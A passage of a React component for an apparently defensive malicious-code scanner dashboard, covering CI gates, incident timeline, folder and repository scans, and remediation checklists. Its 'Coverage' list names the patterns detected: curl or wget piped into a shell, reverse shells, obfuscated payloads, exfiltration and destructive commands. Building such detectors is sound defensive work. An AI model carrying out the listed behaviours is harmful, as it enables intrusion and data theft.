        <div className="panel-head">
          <div>
            <span className="section-tag">CI policy gates</span>
            <h2>Define merge/build guardrails</h2>
            <p>
              Configure policy thresholds and evaluate pass/fail against the currently
              active scan source.
            </p>
          </div>
        </div>

        <div className="ci-grid">
          <label className="field">
            <span>Block if critical findings exist</span>
            <select
              value={ciPolicy.blockOnCritical ? "yes" : "no"}
              onChange={(event) =>
                setCiPolicy((current) => ({
                  ...current,
                  blockOnCritical: event.target.value === "yes"
                }))
              }
            >
              <option value="yes">Yes</option>
              <option value="no">No</option>
            </select>
          </label>
          <label className="field">
            <span>Max average risk score</span>
            <input
              type="number"
              min="0"
              max="100"
              value={ciPolicy.maxAverageScore}
              onChange={(event) =>
                setCiPolicy((current) => ({
                  ...current,
                  maxAverageScore: Number(event.target.value || 0)
                }))
              }
            />
          </label>
          <label className="field">
            <span>Max critical files allowed</span>
            <input
              type="number"
              min="0"
              value={ciPolicy.maxCriticalFiles}
              onChange={(event) =>
                setCiPolicy((current) => ({
                  ...current,
                  maxCriticalFiles: Number(event.target.value || 0)
                }))
              }
            />
          </label>
        </div>

        <div className={currentCiGate.status === "pass" ? "ci-result pass" : "ci-result fail"}>
          <strong>
            CI Gate: {currentCiGate.status === "pass" ? "PASS" : "FAIL"} ({activeSource})
          </strong>
          {currentCiGate.reasons.length ? (
            <ul className="clean-list">
              {currentCiGate.reasons.map((reason) => (
                <li key={reason}>{reason}</li>
              ))}
            </ul>
          ) : (
            <p>Current scan source satisfies all policy gate conditions.</p>
          )}
        </div>
      </section>

      <section className="panel soc-panel">
        <div className="panel-head">
          <div>
            <span className="section-tag">SOC investigation timeline</span>
            <h2>Auto-built incident timeline</h2>
            <p>
              Tracks detection time, affected files, suspicious commands, and
              remediation progress for the active source.
            </p>
          </div>
        </div>

        <div className="soc-summary-grid">
          <article>
            <strong>{formatDateTime(incidentTimeline.generatedAt)}</strong>
            <span>Detection time</span>
          </article>
          <article>
            <strong>{incidentTimeline.affectedFiles.length}</strong>
            <span>Affected files</span>
          </article>
          <article>
            <strong>{incidentTimeline.suspiciousCommands.length}</strong>
            <span>Suspicious commands</span>
          </article>
          <article>
            <strong>{incidentTimeline.progressPercent}%</strong>
            <span>Remediation progress</span>
          </article>
        </div>

        <div className="soc-events">
          {incidentTimeline.events.map((event) => (
            <article key={`${event.title}-${event.meta}`} className="soc-event">
              <div className="soc-dot" />
              <div className="soc-content">
                <h3>{event.title}</h3>
                <p>{event.detail}</p>
                <span>{event.meta}</span>
              </div>
            </article>
          ))}
        </div>
      </section>

      <section className="workspace">
        <div className="panel scan-panel">
          <div className="panel-head">
            <div>
              <span className="section-tag">Live scanner</span>
              <h2>Analyze pasted code or upload a folder</h2>
              <p>Use quick scan for snippets and folder scan for multi-file projects.</p>
            </div>
            <div className="scan-status">
              <span className={isAnalyzing ? "status-chip busy" : "status-chip"}>
                {isAnalyzing ? "Analyzing..." : "Ready"}
              </span>
            </div>
          </div>

          <div className="controls-row">
            <label className="field">
              <span>Language</span>
              <select
                value={language}
                onChange={(event) => {
                  setLanguage(event.target.value);
                  setActiveSource("manual");
                }}
              >
                {languageOptions.map((option) => (
                  <option key={option.value} value={option.value}>
                    {option.label}
                  </option>
                ))}
              </select>
            </label>
          </div>

          <div className="sample-row">
            {demoScenarios.map((sample) => (
              <button
                key={sample.key}
                className="sample-button"
                onClick={() => {
                  setLanguage(sample.language);
                  setCode(sample.code);
                  setActiveSource("manual");
                }}
                type="button"
              >
                {sample.label}
              </button>
            ))}
          </div>

          <div className="folder-actions">
            <button
              className="folder-upload-button"
              type="button"
              onClick={() => folderInputRef.current?.click()}
              disabled={isFolderScanning}
            >
              {isFolderScanning ? "Scanning Folder..." : "Upload Folder For Scan"}
            </button>
            <input
              ref={folderInputRef}
              className="folder-input"
              type="file"
              webkitdirectory=""
              directory=""
              multiple
              onChange={handleFolderUpload}
            />
            <p className="folder-hint">
              Supports text-based files only. Current limits: {maxFileCount} files,{" "}
              {Math.round(maxFileSizeBytes / 1000)}KB per file.
            </p>
            {folderError && <p className="folder-error">{folderError}</p>}
          </div>

          <div className="repo-actions">
            <h3>Repository scan</h3>
            <p>
              Scan a remote Git repository and apply CI policy gates before merge.
            </p>
            <div className="repo-grid">
              <label className="field">
                <span>Repository URL</span>
                <input
                  type="url"
                  value={repoUrl}
                  onChange={(event) => setRepoUrl(event.target.value)}
                  placeholder="https://github.com/org/repo.git"
                />
              </label>
              <label className="field">
                <span>Branch</span>
                <input
                  type="text"
                  value={repoBranch}
                  onChange={(event) => setRepoBranch(event.target.value)}
                  placeholder="main"
                />
              </label>
            </div>
            <button
              className="repo-scan-button"
              type="button"
              onClick={handleRepoScan}
              disabled={isRepoScanning}
            >
              {isRepoScanning ? "Scanning Repository..." : "Run Repository Scan"}
            </button>
            {repoError ? <p className="folder-error">{repoError}</p> : null}
          </div>

          <label className="editor">
            <span>Code input</span>
            <textarea
              value={code}
              onChange={(event) => {
                setCode(event.target.value);
                setActiveSource("manual");
              }}
              placeholder="Paste bash or source code here..."
              spellCheck="false"
            />
          </label>
        </div>

        <div className="panel score-panel">
          <span className="section-tag">Risk posture</span>
          <div className="score-ring">
            <div>
              <strong>{activeRiskScore ?? "--"}</strong>
              <span>{activeRiskBand || "Pending"}</span>
            </div>
          </div>
          <div className="stat-grid">
            <article>
              <strong>{activeCriticalCount || 0}</strong>
              <span>{folderReport ? "Critical files" : "Critical hits"}</span>
            </article>
            <article>
              <strong>{activeSuspiciousCount || 0}</strong>
              <span>{folderReport ? "Total findings" : "Suspicious lines"}</span>
            </article>
            <article>
              <strong>{activeTotalCount || 0}</strong>
              <span>{folderReport ? "Scanned files" : "Total lines"}</span>
            </article>
          </div>
          <p className="panel-note">{activeScoreSummary}</p>
        </div>
      </section>

      <section className="results">
        <div className="panel findings-panel">
          <div className="panel-head">
            <div>
              <span className="section-tag">Detailed findings</span>
              <h2>Malicious entity overview and cure methodology</h2>
            </div>
            <div className="head-actions no-print">
              <button type="button" className="action-button" onClick={handleManualPdfExport}>
                Export PDF Report
              </button>
            </div>
          </div>

          <div className="report-meta print-only">
            <p>Generated at: {formatDateTime(new Date().toISOString())}</p>
            <p>Mode: Manual snippet analysis</p>
          </div>

          <div className="finding-list">
            {sortedFindings.length ? (
              sortedFindings.map((finding) => (
                <article key={finding.id} className="finding-card">
                  <div className="finding-top">
                    <div>
                      <h3>{finding.title}</h3>
                      <p>{finding.description}</p>
                    </div>
                    <span className={`severity ${finding.severity}`}>
                      {severityLabel(finding.severity)}
                    </span>
                  </div>

                  <div className="detail-grid">
                    <div className="detail-block">
                      <h4>Malicious Entity Overview</h4>
                      <p>{finding.entityOverview}</p>
                    </div>
                    <div className="detail-block">
                      <h4>Attack Mechanism</h4>
                      <p>{finding.attackMechanism}</p>
                    </div>
                  </div>

                  <div className="detail-block">
                    <h4>Key Risk Signals</h4>
                    <ul className="clean-list">
                      {finding.riskSignals.map((signal) => (
                        <li key={signal}>{signal}</li>
                      ))}
                    </ul>
                  </div>

                  <RemediationChecklist
                    checklist={checklist}
                    idPrefix={`manual:${language}`}
                    finding={finding}
                    onToggle={handleToggleChecklist}
                  />

                  <div className="finding-bottom finding-stack">
                    <strong>Impact weight: {finding.weight}/40</strong>
                    <span>{finding.remediation}</span>
                  </div>

                  <div className="match-list">
                    {finding.matches.map((match) => (
                      <div key={`${finding.id}-${match.line}`} className="match-item">
                        <span>Line {match.line}</span>
                        <code>{match.content}</code>
                      </div>
                    ))}
                  </div>

                  <div className="detail-block">
                    <h4>Detailed Cure Methodology</h4>
                    <div className="cure-columns">
                      <div>
                        <h5>Immediate Containment</h5>
                        <ul className="clean-list">
                          {finding.cureMethodology.containment.map((step) => (
                            <li key={step}>{step}</li>
                          ))}
                        </ul>
                      </div>
                      <div>
                        <h5>Eradication</h5>
                        <ul className="clean-list">
                          {finding.cureMethodology.eradication.map((step) => (
                            <li key={step}>{step}</li>
                          ))}
                        </ul>
                      </div>
                      <div>
                        <h5>Hardening</h5>
                        <ul className="clean-list">
                          {finding.cureMethodology.hardening.map((step) => (
                            <li key={step}>{step}</li>
                          ))}
                        </ul>
                      </div>
                      <div>
                        <h5>Validation</h5>
                        <ul className="clean-list">
                          {finding.cureMethodology.validation.map((step) => (
                            <li key={step}>{step}</li>
                          ))}
                        </ul>
                      </div>
                    </div>
                  </div>
                </article>
              ))
            ) : (
              <article className="empty-state">
                <h3>No suspicious rules matched</h3>
                <p>
                  The current input did not trigger known signatures. Treat this as
                  a clean first pass, not a final safety guarantee.
                </p>
              </article>
            )}
          </div>
        </div>

        <div className="panel timeline-panel">
          <span className="section-tag">Coverage</span>
          <h2>What this detector currently checks</h2>
          <div className="timeline">
            {[
              "Remote script execution such as curl or wget piped directly into a shell.",
              "Reverse shell behavior and dynamic command execution patterns.",
              "Encoded payloads and obfuscation techniques used to hide intent.",
              "Persistence changes, install hooks, exfiltration, and destructive commands."
            ].map((step) => (
              <div key={step} className="timeline-item">
                <span className="timeline-dot" />
                <p>{step}</p>
              </div>
            ))}
          </div>
        </div>
      </section>

      <section className="panel repo-report-panel">
        <div className="panel-head">
          <div>
            <span className="section-tag">Repository report</span>
            <h2>Repo scanning + CI gate outcome</h2>
            <p>
              This section summarizes remote repository findings and shows gate
              readiness for pipeline enforcement.
            </p>
          </div>
          {repoReport ? (
            <div className="head-actions no-print">
              <button
                type="button"
                className="action-button"
                onClick={handleRepositoryPdfExport}
              >
                Download Repository Report
              </button>
            </div>
          ) : null}
        </div>
        {repoReport ? (
          <div className="repo-report-content">
            <div className="folder-summary-grid">
              <article>
                <strong>{repoReport.scannedFiles}</strong>
                <span>Scanned files</span>
              </article>
              <article>
                <strong>{repoReport.suspiciousFileCount}</strong>
                <span>Suspicious files</span>
              </article>
              <article>
                <strong>{repoReport.criticalFileCount}</strong>
                <span>Critical files</span>
              </article>
              <article>
                <strong>{repoReport.averageScore}</strong>
                <span>Average risk score</span>
              </article>
            </div>
            <div className="folder-meta">
              <p>
                <strong>Repository:</strong> {repoReport.folderName}
              </p>
              <p>
                <strong>URL:</strong> {repoReport.repoUrl}
              </p>
              <p>
                <strong>Branch:</strong> {repoReport.branch}
              </p>
              <p>
                <strong>Top risk file:</strong> {repoReport.topRiskFile}
              </p>
            </div>
            <div className={currentCiGate.status === "pass" ? "ci-result pass" : "ci-result fail"}>
              <strong>
                Repository CI gate status:{" "}
                {currentCiGate.status === "pass" ? "PASS" : "FAIL"}
              </strong>
              {currentCiGate.reasons.length ? (
                <ul className="clean-list">
                  {currentCiGate.reasons.map((reason) => (
                    <li key={`repo-${reason}`}>{reason}</li>
                  ))}
                </ul>
              ) : (
                <p>Repository is ready to pass configured CI policy gates.</p>
              )}
            </div>
            <div className="repo-findings-list">
              {repoReport.files.slice(0, 12).map((file) => (
                <article key={`repo-file-${file.path}`} className="folder-file-card">
                  <div className="folder-file-top">
                    <div>
                      <h4>{file.path}</h4>
                      <p>{file.summary}</p>
                    </div>
                    <span className={`severity ${file.topSeverity}`}>
                      {severityLabel(file.topSeverity)}
                    </span>
                  </div>
                  <div className="folder-file-metrics">
                    <span>Score: {file.score}</span>
                    <span>Language: {file.language}</span>
                    <span>Findings: {file.findings.length}</span>
                  </div>
                </article>
              ))}
            </div>
          </div>
        ) : (
          <article className="empty-state">
            <h3>No repository scan yet</h3>
            <p>Enter a repo URL above and run repository scan to populate this section.</p>
          </article>
        )}
      </section>

      <section className="panel folder-report-panel">
        <div className="panel-head">
          <div>
            <span className="section-tag">Folder report</span>
            <h2>Organized multi-file analysis with detailed cures</h2>
            <p>
              Filter risky files by severity, select a file, and inspect detailed
              malicious entity explanations with cure methodology.
            </p>
          </div>
          {folderReport ? (
            <div className="head-actions no-print">
              <button type="button" className="action-button" onClick={handleFolderPdfExport}>
                Export Folder PDF
              </button>
            </div>
          ) : null}
        </div>

        {folderReport ? (
          <div className="folder-report-content">
            <div className="report-meta print-only">
              <p>Generated at: {formatDateTime(folderReport.generatedAt)}</p>
              <p>Folder: {folderReport.folderName}</p>
            </div>

            <div className="folder-summary-grid">
              <article>
                <strong>{folderReport.totalFiles}</strong>
                <span>Total files</span>
              </article>
              <article>
                <strong>{folderReport.scannedFiles}</strong>
                <span>Scanned files</span>
              </article>
              <article>
                <strong>{folderReport.suspiciousFileCount}</strong>
                <span>Suspicious files</span>
              </article>
              <article>
                <strong>{folderReport.criticalFileCount}</strong>
                <span>Critical files</span>
              </article>
              <article>
                <strong>{folderReport.totalFindings}</strong>
                <span>Total entities</span>
              </article>
              <article>
                <strong>{folderReport.averageScore}</strong>
                <span>Average risk score</span>
              </article>
            </div>

            <div className="folder-meta">
              <p>
                <strong>Folder:</strong> {folderReport.folderName}
              </p>
              <p>
                <strong>Top risk file:</strong> {folderReport.topRiskFile}
              </p>
              <p>
                <strong>Skipped files:</strong> {folderReport.skippedFiles}
              </p>
              <p>
                <strong>Report generated:</strong> {formatDateTime(folderReport.generatedAt)}
              </p>
            </div>

            <div className="folder-filter-row no-print">
              <label className="field">
                <span>Severity filter</span>
                <select
                  value={folderSeverityFilter}
                  onChange={(event) => {
                    setFolderSeverityFilter(event.target.value);
                    setSelectedFolderFilePath("");
                  }}
                >
                  <option value="all">All severities</option>
                  <option value="critical">Critical</option>
                  <option value="high">High</option>
                  <option value="medium">Medium</option>
                  <option value="low">Low</option>
                </select>
              </label>
            </div>

            <div className="folder-report-grid">
              <div className="folder-file-list">
                <h3>Flagged files</h3>
                {filteredFolderFiles.length ? (
                  filteredFolderFiles.map((file) => (
                    <button
                      key={file.path}
                      className={
                        selectedFolderFile?.path === file.path
                          ? "folder-file-card active"
                          : "folder-file-card"
                      }
                      type="button"
                      onClick={() => setSelectedFolderFilePath(file.path)}
                    >
                      <div className="folder-file-top">
                        <div>
                          <h4>{file.path}</h4>
                          <p>{file.summary}</p>
                        </div>
                        <span className={`severity ${file.topSeverity}`}>
                          {severityLabel(file.topSeverity)}
                        </span>
                      </div>
                      <div className="folder-file-metrics">
                        <span>Score: {file.score}</span>
                        <span>Language: {file.language}</span>
                        <span>Findings: {file.findings.length}</span>
                      </div>
                    </button>
                  ))
                ) : (
                  <article className="empty-state">
                    <h3>No files in this filter</h3>
                    <p>Try a wider severity filter to view all flagged files.</p>
                  </article>
                )}
              </div>

              <div className="folder-cure-panel">
                <h3>Selected file deep dive</h3>
                {selectedFolderFile ? (
                  <div className="file-drilldown">
                    <div className="detail-block">
                      <h4>{selectedFolderFile.path}</h4>
                      <p>{selectedFolderFile.summary}</p>
                    </div>

                    {selectedFolderFile.findings.map((finding) => (
                      <article
                        key={`${selectedFolderFile.path}-${finding.id}`}
                        className="drill-card"
                      >
                        <div className="finding-top">
                          <div>
                            <h4>{finding.title}</h4>
                            <p>{finding.description}</p>
                          </div>
                          <span className={`severity ${finding.severity}`}>
                            {severityLabel(finding.severity)}
                          </span>
                        </div>

                        <div className="detail-grid">
                          <div className="detail-block">
                            <h5>Entity overview</h5>
                            <p>{finding.entityOverview}</p>
                          </div>
                          <div className="detail-block">
                            <h5>Attack mechanism</h5>
                            <p>{finding.attackMechanism}</p>
                          </div>
                        </div>

                        <RemediationChecklist
                          checklist={checklist}
                          idPrefix={`folder:${selectedFolderFile.path}`}
                          finding={finding}
                          onToggle={handleToggleChecklist}
                        />

                        <div className="detail-block">
                          <h5>Evidence lines</h5>
                          <div className="match-list">
                            {finding.matches?.length ? (
                              finding.matches.map((match) => (
                                <div
                                  key={`${selectedFolderFile.path}-${finding.id}-${match.line}`}
                                  className="match-item"
                                >
                                  <span>Line {match.line}</span>
                                  <code>{match.content}</code>
                                </div>
                              ))
                            ) : (
                              <p>No line-level evidence available.</p>
                            )}
                          </div>
                        </div>

                        <div className="detail-block">
                          <h5>Cure methodology</h5>
                          <div className="cure-columns">
                            <div>
                              <h6>Containment</h6>
                              <ul className="clean-list">
                                {finding.cureMethodology.containment.map((step) => (
                                  <li key={step}>{step}</li>
                                ))}
                              </ul>
                            </div>
                            <div>
                              <h6>Eradication</h6>
                              <ul className="clean-list">
                                {finding.cureMethodology.eradication.map((step) => (
                                  <li key={step}>{step}</li>
                                ))}
                              </ul>
                            </div>
                            <div>
                              <h6>Hardening</h6>
                              <ul className="clean-list">
                                {finding.cureMethodology.hardening.map((step) => (
                                  <li key={step}>{step}</li>
                                ))}
                              </ul>
                            </div>
                            <div>
                              <h6>Validation</h6>
                              <ul className="clean-list">
                                {finding.cureMethodology.validation.map((step) => (
                                  <li key={step}>{step}</li>
                                ))}
                              </ul>
                            </div>
                          </div>
                        </div>
                      </article>
                    ))}
                  </div>
                ) : (
                  <article className="empty-state">
                    <h3>No file selected</h3>
                    <p>Select a flagged file to inspect detailed malicious entities.</p>
                  </article>
                )}
              </div>
            </div>
          </div>
        ) : (
          <article className="empty-state">
            <h3>No folder scan yet</h3>
            <p>
              Upload a folder to generate organized file-level detections and a
              detailed cure methodology report.
            </p>
          </article>
        )}
      </section>
    </div>
  );
}
